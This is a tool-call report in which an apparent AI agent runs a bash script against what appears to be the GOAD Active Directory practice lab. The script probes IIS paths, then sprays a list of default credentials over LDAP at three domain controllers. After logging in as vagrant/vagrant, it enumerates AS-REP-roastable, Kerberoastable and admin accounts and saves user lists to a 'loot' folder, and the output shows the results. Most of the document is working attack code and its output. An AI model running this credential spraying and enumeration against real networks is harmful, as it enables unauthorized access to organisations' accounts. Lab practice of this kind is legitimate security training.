# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-2
- **Identifier**: iis_22_23_probe_and_ldap_userl
- **Call ID**: 3G1DZBYKSkDAAO2NTlP94h4Tult

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |
    set +e
    echo '=== A) IIS 80/Default.aspx probe on .22/.23 ==='
    python3 - <<'PY'
    import urllib.request, ssl, re
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    for ip in ['192.168.56.22','192.168.56.23']:
        print(f'\n--- {ip} ---')
        for path in ['/','/Default.aspx','/aspnet_client/','/upload/','/uploads/','/files/','/docs/']:
            url = f'http://{ip}{path}'
            try:
                r = urllib.request.urlopen(url, timeout=5, context=ctx)
                body = r.read(2000).decode('utf-8','ignore')
                print(f'  {url}  HTTP {r.status}  len={len(body)}  sig={body[:200].strip()[:80]}')
            except urllib.error.HTTPError as e:
                print(f'  {url}  HTTP {e.code}')
            except Exception as e:
                print(f'  {url}  ERR {type(e).__name__}: {e}')
    PY
    echo ''
    echo '=== B) LDAP userlist on three DCs via known default creds (kerbrute-style guess) ==='
    python3 - <<'PY'
    import ldap3, sys
    DC_LIST = [
        ('192.168.56.10', 'DC=sevenkingdoms,DC=local', 'SEVENKINGDOMS'),
        ('192.168.56.11', 'DC=north,DC=sevenkingdoms,DC=local', 'NORTH'),
        ('192.168.56.12', 'DC=essos,DC=local', 'ESSOS'),
    ]
    # Try a few GOAD default creds
    CRED_LIST = [
        ('vagrant','vagrant'),
        ('administrator','vagrant'),
        ('Administrator','vagrant'),
        ('admin','admin'),
        ('admin','password'),
        ('administrator','password'),
        ('Administrator','Password123'),
        ('administrator','Password1'),
        ('goad','goad'),
        ('test','test'),
        ('user','user'),
        ('administrator','Passw0rd'),
        ('Administrator','Passw0rd'),
        ('administrator','Welcome1'),
    ]
    from ldap3 import Server, Connection, ALL, SUBTREE
    for ip, base_dn, realm in DC_LIST:
        print(f'\n--- {realm} @ {ip} ---')
        for u, p in CRED_LIST:
            try:
                srv = Server(f'ldap://{ip}:389', get_info=ALL, connect_timeout=5)
                c = Connection(srv, user=f'{realm}\\{u}', password=p, auto_bind=True, receive_timeout=10)
                print(f'  AUTH OK: {u}/{p}')
                c.search(search_base=base_dn, search_filter='(objectClass=user)',
                         search_scope=SUBTREE,
                         attributes=['sAMAccountName','userAccountControl','servicePrincipalName','description','memberOf','adminCount'],
                         paged_size=200)
                users=[]
                for e in c.entries:
                    sam = str(e.sAMAccountName) if 'sAMAccountName' in e else ''
                    if not sam or sam.endswith('$'):
                        continue
                    uac = e.userAccountControl.value if 'userAccountControl' in e else None
                    spn = [str(s) for s in e.servicePrincipalName] if 'servicePrincipalName' in e and e.servicePrincipalName else []
                    desc = str(e.description) if 'description' in e and e.description else ''
                    admin = (str(e.adminCount) == '1') if 'adminCount' in e and e.adminCount else False
                    users.append({'sam':sam,'uac':uac,'spn':spn,'desc':desc,'admin':admin})
                asrep = [u for u in users if u['uac'] is not None and (int(u['uac'])&0x400000)]
                kerb = [u for u in users if u['spn']]
                admins = [u for u in users if u['admin']]
                print(f'  users={len(users)}  ASREP={len(asrep)}  Kerb={len(kerb)}  adminCount={len(admins)}')
                for x in asrep[:20]:
                    print(f'    [ASREP] {x["sam"]:<30} uac={x["uac"]}  desc={x["desc"]}')
                for x in kerb[:30]:
                    print(f'    [KERB ] {x["sam"]:<30} spn={x["spn"]}')
                for x in admins[:30]:
                    print(f'    [ADM  ] {x["sam"]:<30} desc={x["desc"]}')
                c.unbind()
                with open(f'/tmp/loot/users_{realm.lower()}.txt','w') as f:
                    for u2 in users:
                        f.write(u2['sam']+'\n')
                break
            except ldap3.core.exceptions.LDAPBindError:
                continue
            except Exception as e:
                print(f'  ERR {u}/{p}: {type(e).__name__}: {e}')
                break
        else:
            print('  ALL CREDS FAILED')
    PY
    echo ''
    echo '=== saved userlists ==='
    ls -la /tmp/loot/ 2>&1
    for f in /tmp/loot/users_*.txt; do
      echo "--- $f ($(wc -l < $f) lines) ---"
      head -10 "$f"
    done
shell: ""
timeout: 120
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 120 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2291022048.sh
[info] Stdout(stream):
=== A) IIS 80/Default.aspx probe on .22/.23 ===

--- 192.168.56.22 ---
  http://192.168.56.22/  HTTP 200  len=149  sig=<html>
    <head>
    </head>
    <body>
        <p>Please follow <a href="/Defa
  http://192.168.56.22/Default.aspx  HTTP 200  len=1037  sig=<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head><title>

  http://192.168.56.22/aspnet_client/  HTTP 403
  http://192.168.56.22/upload/  HTTP 403
  http://192.168.56.22/uploads/  HTTP 404
  http://192.168.56.22/files/  HTTP 404
  http://192.168.56.22/docs/  HTTP 404

--- 192.168.56.23 ---
  http://192.168.56.23/  HTTP 200  len=703  sig=<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/x
  http://192.168.56.23/Default.aspx  HTTP 404
  http://192.168.56.23/aspnet_client/  HTTP 403
  http://192.168.56.23/upload/  HTTP 404
  http://192.168.56.23/uploads/  HTTP 404
  http://192.168.56.23/files/  HTTP 404
  http://192.168.56.23/docs/  HTTP 404

=== B) LDAP userlist on three DCs via known default creds (kerbrute-style guess) ===

--- SEVENKINGDOMS @ 192.168.56.10 ---
  AUTH OK: vagrant/vagrant
  users=15  ASREP=0  Kerb=1  adminCount=5
    [KERB ] krbtgt                         spn=['kadmin/changepw']
    [ADM  ] Administrator                  desc=Built-in account for administering the computer/domain
    [ADM  ] vagrant                        desc=Vagrant User
    [ADM  ] krbtgt                         desc=Key Distribution Center Service Account
    [ADM  ] cersei.lannister               desc=Cersei Lanister
    [ADM  ] robert.baratheon               desc=Robert Lanister

--- NORTH @ 192.168.56.11 ---
  AUTH OK: vagrant/vagrant
  users=16  ASREP=1  Kerb=4  adminCount=6
    [ASREP] brandon.stark                  uac=4260352  desc=Brandon Stark
    [KERB ] krbtgt                         spn=['kadmin/changepw']
    [KERB ] sansa.stark                    spn=['HTTP/eyrie.north.sevenkingdoms.local']
    [KERB ] jon.snow                       spn=['CIFS/thewall.north.sevenkingdoms.local', 'HTTP/thewall.north.sevenkingdoms.local']
    [KERB ] sql_svc                        spn=['MSSQLSvc/castelblack.north.sevenkingdoms.local', 'MSSQLSvc/castelblack.north.sevenkingdoms.local:1433']
    [ADM  ] Administrator                  desc=Built-in account for administering the computer/domain
    [ADM  ] vagrant                        desc=Vagrant User
    [ADM  ] krbtgt                         desc=Key Distribution Center Service Account
    [ADM  ] eddard.stark                   desc=Eddard Stark
    [ADM  ] catelyn.stark                  desc=Catelyn Stark
    [ADM  ] robb.stark                     desc=Robb Stark

--- ESSOS @ 192.168.56.12 ---
  AUTH OK: vagrant/vagrant
  users=12  ASREP=1  Kerb=2  adminCount=5
    [ASREP] missandei                      uac=4260352  desc=missandei
    [KERB ] krbtgt                         spn=['kadmin/changepw']
    [KERB ] sql_svc                        spn=['MSSQLSvc/braavos.essos.local', 'MSSQLSvc/braavos.essos.local:1433']
    [ADM  ] Administrator                  desc=Built-in account for administering the computer/domain
    [ADM  ] vagrant                        desc=Vagrant User
    [ADM  ] krbtgt                         desc=Key Distribution Center Service Account
    [ADM  ] daenerys.targaryen             desc=Darnerys Targaryen
    [ADM  ] drogon                         desc=drogon

=== saved userlists ===
total 100
drwxrwxrwx   2 root root  4096 7月   4 09:56 .
drwxrwxrwt 351 root root 81920 7月   4 09:57 ..
-rw-rw-rw-   1 root root   137 7月   4 09:57 users_essos.txt
-rw-rw-rw-   1 root root   173 7月   4 09:57 users_north.txt
-rw-rw-rw-   1 root root   211 7月   4 09:57 users_sevenkingdoms.txt
--- /tmp/loot/users_essos.txt (12 lines) ---
Administrator
Guest
DefaultAccount
vagrant
krbtgt
daenerys.targaryen
viserys.targaryen
khal.drogo
jorah.mormont
missandei

[info] Stdout(stream):
--- /tmp/loot/users_north.txt (16 lines) ---
Administrator
Guest
vagrant
krbtgt
arya.stark
eddard.stark
catelyn.stark
robb.stark
sansa.stark
brandon.stark
--- /tmp/loot/users_sevenkingdoms.txt (15 lines) ---
Administrator
Guest
vagrant
krbtgt
tywin.lannister
jaime.lannister
cersei.lannister
tyron.lannister
robert.baratheon
joffrey.baratheon

[info] Execution completed in 1s
``````````

## STDERR

(empty)
